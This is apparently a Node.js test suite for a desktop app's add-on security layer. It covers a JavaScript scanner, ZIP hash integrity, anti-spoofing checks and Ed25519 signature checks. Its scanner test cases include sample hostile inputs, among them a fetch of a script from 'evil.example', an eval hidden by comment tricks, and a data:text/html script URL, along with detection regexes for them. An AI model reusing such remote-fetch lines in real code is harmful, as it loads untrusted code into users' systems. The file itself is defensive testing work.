import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { performance } from 'node:perf_hooks';
import {
  INTERNAL_ZIP_SHA256,
  scanJs,
  prepareDlcZipInstall,
  validateDlcPackageFiles,
  verifyTrustedEngineFiles,
  verifyTrustedUiAddonFiles,
} from '../src/dlc/dlc-paradigm.mjs';
import { parseSafeZipBuffer } from '../src/dlc/dlc-zip.mjs';
import {
  importOfflineZip,
  installRemotePack,
  installVerifiedZipBuffer,
  validateDlcPackManifest,
  validateZipEntryPath,
} from '../src/dlc/dlc-manager.mjs';
import { sha256Hex } from '../src/dlc/dlc-integrity.mjs';
import { buildDlcIntegritySignPayload } from '../src/config/dlc-trust-roots.cjs';

const tmp = (name) => fs.mkdtempSync(path.join(os.tmpdir(), `prism-10wh-dlc-${name}-`));

function buildZip(files, method = 8) {
  const localParts = [];
  const cdParts = [];
  let offset = 0;
  for (const [name, value] of Object.entries(files)) {
    const nameBuf = Buffer.from(name, 'utf8');
    const data = Buffer.isBuffer(value) ? value : Buffer.from(value, 'utf8');
    const crc = (typeof zlib.crc32 === 'function' ? zlib.crc32(data) : 0) >>> 0;
    const comp = method === 8 ? zlib.deflateRawSync(data, { level: 1 }) : data;
    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(0, 6);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt32LE(crc, 14);
    lfh.writeUInt32LE(comp.length, 18);
    lfh.writeUInt32LE(data.length, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    localParts.push(lfh, nameBuf, comp);

    const cd = Buffer.alloc(46);
    cd.writeUInt32LE(0x02014b50, 0);
    cd.writeUInt16LE(20, 4);
    cd.writeUInt16LE(20, 6);
    cd.writeUInt16LE(0, 8);
    cd.writeUInt16LE(method, 10);
    cd.writeUInt32LE(crc, 16);
    cd.writeUInt32LE(comp.length, 20);
    cd.writeUInt32LE(data.length, 24);
    cd.writeUInt16LE(nameBuf.length, 28);
    cd.writeUInt32LE((0o100644 << 16) >>> 0, 38);
    cd.writeUInt32LE(offset, 42);
    cdParts.push(cd, nameBuf);
    offset += 30 + nameBuf.length + comp.length;
  }
  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(Object.keys(files).length, 8);
  eocd.writeUInt16LE(Object.keys(files).length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...localParts, cdBuf, eocd]);
}

// Reference implementation copied verbatim from pre-optimization baseline for strict equivalence checks
function legacyStripJsComments(source) {
  let output = '', quote = '', escaped = false;
  for (let i = 0; i < source.length; i += 1) {
    const char = source[i], next = source[i + 1];
    if (quote) {
      output += char;
      if (escaped) escaped = false;
      else if (char === '\\') escaped = true;
      else if (char === quote) quote = '';
    } else if (char === '"' || char === "'" || char === '`') {
      quote = char;
      output += char;
    } else if (char === '/' && next === '/') {
      output += ' ';
      while (i + 1 < source.length && source[i + 1] !== '\n' && source[i + 1] !== '\r') i += 1;
    } else if (char === '/' && next === '*') {
      output += ' ';
      i += 2;
      while (i < source.length && !(source[i] === '*' && source[i + 1] === '/')) i += 1;
      i += 1;
    } else output += char;
  }
  return output;
}

function legacyScanJs(buffer) {
  const source = legacyStripJsComments(Buffer.from(buffer).toString('utf8'));
  if (/\.(?:innerHTML|outerHTML|insertAdjacentHTML)\b|\bdocument\s*\.\s*write(?:ln)?\s*\(|\bsrcdoc\b/i.test(source)) return 'html_injection_api';
  if (/\b(?:eval|Function|import)\s*\(/.test(source)) return 'dynamic_code_execution';
  if (/data\s*:\s*text\/html/i.test(source)) return 'html_data_url';
  for (const match of source.matchAll(/https?:\/\/[^\s"'`<>)}\]]+/gi)) {
    const raw = match[0].replace(/[.,;]+$/, '');
    try {
      const parsed = new URL(raw);
      if (parsed.username || parsed.password) return 'untrusted_external_url';
      if (raw === 'http://www.w3.org/2000/svg' || raw === 'http://www.w3.org/1999/xlink' || raw === 'http://www.w3.org/1999/xhtml') continue;
      if (parsed.origin === 'https://rmvdesi.github.io' && parsed.pathname.startsWith('/obsidian-prism/') && !/%(?:2f|5c)/i.test(parsed.pathname)) continue;
      if (parsed.protocol === 'http:' && ['127.0.0.1', 'localhost'].includes(parsed.hostname)) continue;
    } catch { /* fall through */ }
    return 'untrusted_external_url';
  }
  return null;
}

test('stripJsComments slice-cursor stays equivalent to legacy scanner across quote, escape, CRLF, and obfuscation boundaries', () => {
  const cases = [
    ['empty', '', null],
    ['trailing-slash', 'const a = 10 /', null],
    ['escaped-backslash-single', "const s = '\\\\'; /* c */ const ok = 1;", null],
    ['escaped-backslash-double-then-eval', 'const s = "\\\\"; eval("x");', 'dynamic_code_execution'],
    ['escaped-quote-fake-comment', 'const s = "\\"/*not*/\\""; // trailing\r\nconst n = 2;', null],
    ['template-literal-fake-comment', 'const t = `a // b /* c */ \\` ${1}`; /* real */', null],
    ['template-literal-url-still-caught', 'const t = `http://evil.example/a/*b*/`;', 'untrusted_external_url'],
    ['fake-comment-in-url-string', 'const u = "https://rmvdesi.github.io/obsidian-prism/a/*b*/";', null],
    ['untrusted-url-after-crlf-comment', '// ok\r\nfetch("https://evil.example/x.js");', 'untrusted_external_url'],
    ['comment-token-glue-eval', 'eval/*x*/(1);', 'dynamic_code_execution'],
    ['comment-token-glue-function', 'new Function/*gap*/("return 1")();', 'dynamic_code_execution'],
    ['comment-token-glue-import', 'import/*gap*/("./x.js");', 'dynamic_code_execution'],
    ['comment-inner-html-after-block', '/* benign */ el.innerHTML = "x";', 'html_injection_api'],
    ['comment-data-html-in-string', 'const p = "data:text/html,<script>1</script>";', 'html_data_url'],
    ['adjacent-comments', '/**//**/const x = 1; // eof', null],
    ['unclosed-block-comment-slash', 'const a = 1; /*/', null],
    ['unclosed-block-comment-hides-tail', 'const a = 1; /* unclosed eval(1)', null],
    ['real-code-before-unclosed-comment', 'eval(1); /* unclosed', 'dynamic_code_execution'],
    ['dangling-backslash-in-quote', 'const s = "abc\\', null],
    ['triple-star-comment', 'const a = 1; /***/ eval/**/(2);', 'dynamic_code_execution'],
    ['safe-comments-hide-eval', '// eval(1)\n/* Function(2) */\nconst ok = 3;', null],
    ['win-crlf-line-comment-no-glue', 'eval//comment\r\n(1);', 'dynamic_code_execution'],
    ['unicode-and-regex-like-division', 'const x = (a / b) + (c / d); const msg = "你好 /* 世界 */";', null],
  ];
  for (const [name, source, expected] of cases) {
    const buf = Buffer.from(source, 'utf8');
    const actual = scanJs(buf);
    const ref = legacyScanJs(buf);
    assert.equal(actual, expected, `${name}: expected ${expected}, got ${actual}`);
    assert.equal(actual, ref, `${name}: diverged from legacyScanJs`);
  }
});

test('prepareDlcZipInstall and validateDlcPackageFiles deduplicate SHA-256 digests without bypassing integrity checks', () => {
  const rel = 'bin/obsidian-prism-wgc-bridge.exe';
  const payload = crypto.randomBytes(512 * 1024);
  const exeSha = sha256Hex(payload);
  const manifest = {
    id: 'wallpaper-scene-engine',
    kind: 'engine-dlc',
    name: 'BenchEngine',
    version: '1.1.0',
    compat: { minPrismVersion: '1.0.9', platforms: ['win32'], arch: ['x64'] },
    license: 'GPL-3.0-only',
    integrity: { algorithm: 'sha256', files: { [rel]: exeSha } },
  };
  const zipBuf = buildZip({ 'dlc.manifest.json': JSON.stringify(manifest), [rel]: payload }, 0);
  const zipSha = sha256Hex(zipBuf);
  const trustedEngineReleases = {
    'wallpaper-scene-engine': { zipSha256: [zipSha], files: { [rel]: [exeSha] } },
  };
  const baseOpts = {
    expectedPackId: 'wallpaper-scene-engine',
    expectedKind: 'engine-dlc',
    platform: 'win32',
    arch: 'x64',
    trustedEngineReleases,
  };

  let calls = 0;
  let bytes = 0;
  const countingSha = (buf) => { calls += 1; bytes += buf.byteLength; return sha256Hex(buf); };
  const deps = { parseSafeZipBuffer, validateZipEntryPath, validateDlcPackManifest, sha256Hex: countingSha };

  // 1) Without precomputedZipSha256: 2 calls (1x zipBuf + 1x extracted exe), down from 3
  const rNoPre = prepareDlcZipInstall(zipBuf, baseOpts, deps);
  assert.equal(rNoPre.ok, true);
  assert.equal(calls, 2);
  assert.equal(bytes, zipBuf.byteLength + payload.byteLength);

  // 2) With private INTERNAL_ZIP_SHA256 symbol: 1 call (only 1x extracted exe), total with caller = 2 vs baseline 4 (50% cut)
  calls = 0; bytes = 0;
  const rWithSym = prepareDlcZipInstall(zipBuf, { ...baseOpts, [INTERNAL_ZIP_SHA256]: zipSha }, deps);
  assert.equal(rWithSym.ok, true);
  assert.equal(rWithSym.actualSha, zipSha);
  assert.equal(calls, 1);
  assert.equal(bytes, payload.byteLength);

  // 3) Plaintext precomputedZipSha256 and malformed symbol value are IGNORED and fall back to hashing zipBuf
  calls = 0; bytes = 0;
  const rPlainIgnored = prepareDlcZipInstall(zipBuf, { ...baseOpts, precomputedZipSha256: '0'.repeat(64) }, deps);
  assert.equal(rPlainIgnored.ok, true);
  assert.equal(rPlainIgnored.actualSha, zipSha);
  assert.equal(calls, 2);
  calls = 0; bytes = 0;
  const rBadSym = prepareDlcZipInstall(zipBuf, { ...baseOpts, [INTERNAL_ZIP_SHA256]: zipSha.toUpperCase() }, deps);
  assert.equal(rBadSym.ok, true);
  assert.equal(calls, 2);

  // 4) validateDlcPackageFiles directly deduplicates file hash across verifyTrustedEngineFiles
  calls = 0; bytes = 0;
  const vRes = validateDlcPackageFiles(manifest, new Map([[rel, payload]]), {
    sha256Hex: countingSha, trustedEngineReleases, zipSha256: zipSha,
  });
  assert.equal(vRes.ok, true);
  assert.equal(calls, 1);
  assert.equal(bytes, payload.byteLength);

  // 5) ui-addon deduplicates file hash across verifyTrustedUiAddonFiles
  const jsBuf = Buffer.from('export const v = 1;\n');
  const jsSha = sha256Hex(jsBuf);
  const uiManifest = {
    id: 'test-ui-addon', kind: 'ui-addon', name: 'UI', version: '1.0.0',
    compat: { minPrismVersion: '1.0.9' }, license: 'GPL-3.0-only',
    integrity: { algorithm: 'sha256', files: { 'bundle.js': jsSha } },
  };
  calls = 0; bytes = 0;
  const uiRes = validateDlcPackageFiles(uiManifest, new Map([['bundle.js', jsBuf]]), {
    sha256Hex: countingSha,
    trustedUiReleases: { 'test-ui-addon': { files: { 'bundle.js': [jsSha] } } },
  });
  assert.equal(uiRes.ok, true);
  assert.equal(calls, 1);
  assert.equal(bytes, jsBuf.byteLength);
});

test('external callers cannot spoof precomputedZipSha256 or fileSha256Map, and 1-byte tampering is rejected', async () => {
  const root = tmp('spoof');
  const dlcDir = path.join(root, 'dlc');
  try {
    const rel = 'bin/obsidian-prism-wgc-bridge.exe';
    const goodPayload = Buffer.from('authentic-engine-binary');
    const goodSha = sha256Hex(goodPayload);
    const manifest = {
      id: 'wallpaper-scene-engine', kind: 'engine-dlc', name: 'Engine', version: '1.1.0',
      compat: { minPrismVersion: '1.0.9', platforms: ['win32'], arch: ['x64'] },
      license: 'GPL-3.0-only',
      integrity: { algorithm: 'sha256', files: { [rel]: goodSha } },
    };
    const goodZip = buildZip({ 'dlc.manifest.json': JSON.stringify(manifest), [rel]: goodPayload }, 0);
    const goodZipSha = sha256Hex(goodZip);

    const tamperedPayload = Buffer.from(goodPayload);
    tamperedPayload[0] ^= 0x01;
    const tamperedManifest = { ...manifest, integrity: { algorithm: 'sha256', files: { [rel]: sha256Hex(tamperedPayload) } } };
    const tamperedZip = buildZip({ 'dlc.manifest.json': JSON.stringify(tamperedManifest), [rel]: tamperedPayload }, 0);
    const trustedEngineReleases = {
      'wallpaper-scene-engine': { zipSha256: [goodZipSha], files: { [rel]: [sha256Hex(tamperedPayload)] } },
    };

    // External caller trying to pass fake precomputedZipSha256 directly to prepareDlcZipInstall or installVerifiedZipBuffer MUST still fail
    const spoofedPrepRes = prepareDlcZipInstall(tamperedZip, {
      expectedPackId: 'wallpaper-scene-engine', expectedKind: 'engine-dlc',
      platform: 'win32', arch: 'x64', trustedEngineReleases,
      precomputedZipSha256: '0'.repeat(64),
    }, { parseSafeZipBuffer, validateZipEntryPath, validateDlcPackManifest, sha256Hex });
    assert.equal(spoofedPrepRes.ok, false);
    assert.equal(spoofedPrepRes.code, 'dlc_untrusted_engine_binary');
    assert.equal(spoofedPrepRes.reason, 'untrusted_zip_hash');

    const spoofedZipRes = installVerifiedZipBuffer(tamperedZip, {
      dlcDir, expectedPackId: 'wallpaper-scene-engine', expectedKind: 'engine-dlc',
      platform: 'win32', arch: 'x64', trustedEngineReleases,
      precomputedZipSha256: goodZipSha,
    });
    assert.equal(spoofedZipRes.ok, false);
    assert.equal(spoofedZipRes.code, 'dlc_untrusted_engine_binary');
    assert.equal(spoofedZipRes.reason, 'untrusted_zip_hash');

    // External caller trying to pass fake fileSha256Map to verifyTrustedEngineFiles / verifyTrustedUiAddonFiles MUST still fail
    const spoofEng = verifyTrustedEngineFiles('wallpaper-scene-engine', new Map([[rel, tamperedPayload]]), {
      sha256Hex, checkZipHash: false,
      trustedEngineReleases: { 'wallpaper-scene-engine': { files: { [rel]: [goodSha] } } },
      fileSha256Map: new Map([[rel, goodSha]]),
    });
    assert.equal(spoofEng.ok, false);
    assert.equal(spoofEng.reason, 'untrusted_binary_hash');

    const spoofUi = verifyTrustedUiAddonFiles('test-ui-addon', new Map([['bundle.js', tamperedPayload]]), {
      sha256Hex,
      trustedUiReleases: { 'test-ui-addon': { files: { 'bundle.js': [goodSha] } } },
      fileSha256Map: new Map([['bundle.js', goodSha]]),
    });
    assert.equal(spoofUi.ok, false);
    assert.equal(spoofUi.reason, 'untrusted_ui_addon_hash');

    // importOfflineZip succeeds on authentic zip and rejects 1-bit tampered zip
    const goodPath = path.join(root, 'good.zip');
    fs.writeFileSync(goodPath, goodZip);
    const badFileZip = buildZip({ 'dlc.manifest.json': JSON.stringify(manifest), [rel]: tamperedPayload }, 0);
    const badPath = path.join(root, 'bad.zip');
    fs.writeFileSync(badPath, badFileZip);
    const goodTrust = { 'wallpaper-scene-engine': { zipSha256: [goodZipSha], files: { [rel]: [goodSha] } } };
    assert.equal(importOfflineZip(goodPath, {
      dlcDir, expectedPackId: 'wallpaper-scene-engine', expectedKind: 'engine-dlc', expectedSha256: goodZipSha,
      platform: 'win32', arch: 'x64', trustedEngineReleases: goodTrust,
    }).ok, true);
    assert.equal(importOfflineZip(badPath, {
      dlcDir: path.join(root, 'bad-dlc'), expectedPackId: 'wallpaper-scene-engine', expectedKind: 'engine-dlc',
      expectedSha256: goodZipSha, platform: 'win32', arch: 'x64', trustedEngineReleases: goodTrust,
    }).error, 'sha256_mismatch');

    // installRemotePack succeeds and rejects tampered bytes
    const remoteRes = await installRemotePack('wallpaper-scene-engine', {
      dlcDir: path.join(root, 'remote-dlc'),
      platform: 'win32', arch: 'x64', trustedEngineReleases: goodTrust, skipDnsLookup: true,
      packMeta: {
        id: 'wallpaper-scene-engine', kind: 'engine-dlc',
        url: 'https://rmvdesi.github.io/obsidian-prism/dlc/wallpaper-scene-engine.zip',
        sha256: goodZipSha,
      },
      fetchFn: async () => new Response(goodZip),
    });
    assert.equal(remoteRes.ok, true);

    // Ed25519 signed ui-addon verifies once without duplicate hashing and rejects 1-byte tampering
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
    const pubKeyPem = publicKey.export({ type: 'spki', format: 'pem' });
    const uiFiles = Object.fromEntries([
      'audio-fx.js', 'bento-ui.js', 'keyboard-3d-gl.js',
      'oled-cyber-screen.js', 'pbr-grain-assets.js', 'periodic-picker.js',
    ].map((name) => [name, Buffer.from(`export const file = "${name}";\n`)]));
    const uiUnsigned = {
      id: 'periodic-keyboard-3d', kind: 'ui-addon', parentModule: 'periodicModelPicker',
      name: '3D Periodic Keyboard', version: '9.9.9',
      compat: { minPrismVersion: '1.0.9' }, license: 'GPL-3.0-only',
      integrity: {
        algorithm: 'sha256',
        sigAlg: 'ed25519',
        files: Object.fromEntries(Object.entries(uiFiles).map(([k, v]) => [k, sha256Hex(v)])),
      },
    };
    const sigPayload = buildDlcIntegritySignPayload(uiUnsigned);
    uiUnsigned.integrity.signature = crypto.sign(null, Buffer.from(sigPayload, 'utf8'), privateKey).toString('base64');
    let signedCalls = 0;
    const countSigned = (b) => { signedCalls += 1; return sha256Hex(b); };
    const signedOk = validateDlcPackageFiles(uiUnsigned, new Map(Object.entries(uiFiles)), {
      sha256Hex: countSigned, trustedEd25519Pubkeys: [pubKeyPem],
    });
    assert.equal(signedOk.ok, true);
    assert.equal(signedCalls, Object.keys(uiFiles).length);

    const badUiFiles = { ...uiFiles, 'audio-fx.js': Buffer.from('export const file = "tampered";\n') };
    const signedBad = validateDlcPackageFiles(uiUnsigned, new Map(Object.entries(badUiFiles)), {
      sha256Hex, trustedEd25519Pubkeys: [pubKeyPem],
    });
    assert.equal(signedBad.ok, false);
    assert.equal(signedBad.code, 'dlc_integrity_failed');

    // Signature mismatch with tampered manifest hash must fail closed
    const forgedManifest = {
      ...uiUnsigned,
      integrity: {
        ...uiUnsigned.integrity,
        files: Object.fromEntries(Object.entries(badUiFiles).map(([k, v]) => [k, sha256Hex(v)])),
      },
    };
    const forgedRes = validateDlcPackageFiles(forgedManifest, new Map(Object.entries(badUiFiles)), {
      sha256Hex, trustedEd25519Pubkeys: [pubKeyPem],
    });
    assert.equal(forgedRes.ok, false);
    assert.equal(forgedRes.code, 'dlc_untrusted_ui_addon');
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('adverse conditions: large bundle fast-path, unclosed 10MB comment, and truncated ZIP recovery', () => {
  const bigJs = Buffer.from('const x = 1; const y = "hello world";\n'.repeat(200000)); // ~7.25MB
  const t0 = performance.now();
  assert.equal(scanJs(bigJs), null);
  const dtBig = performance.now() - t0;
  assert.ok(dtBig < 2000, `7.25MB scanJs unexpectedly slow: ${dtBig.toFixed(2)}ms`);

  const unclosed10MB = Buffer.from(`/* ${'a'.repeat(10 * 1024 * 1024)} eval(1)`);
  const t1 = performance.now();
  assert.equal(scanJs(unclosed10MB), null);
  const dtUnclosed = performance.now() - t1;
  assert.ok(dtUnclosed < 1000, `10MB unclosed comment scanJs unexpectedly slow: ${dtUnclosed.toFixed(2)}ms`);

  const truncatedZip = buildZip({ 'dlc.manifest.json': '{"id":"bad"}', 'bundle.js': 'const a = 1;' }).subarray(0, 24);
  const t2 = performance.now();
  const res = prepareDlcZipInstall(truncatedZip, { expectedPackId: 'bad', expectedKind: 'ui-addon' }, {
    parseSafeZipBuffer, validateZipEntryPath, validateDlcPackManifest, sha256Hex,
  });
  const dtTrunc = performance.now() - t2;
  assert.equal(res.ok, false);
  assert.equal(res.error, 'invalid_zip_eocd');
  assert.ok(dtTrunc < 200, `truncated ZIP recovery unexpectedly slow: ${dtTrunc.toFixed(2)}ms`);
});
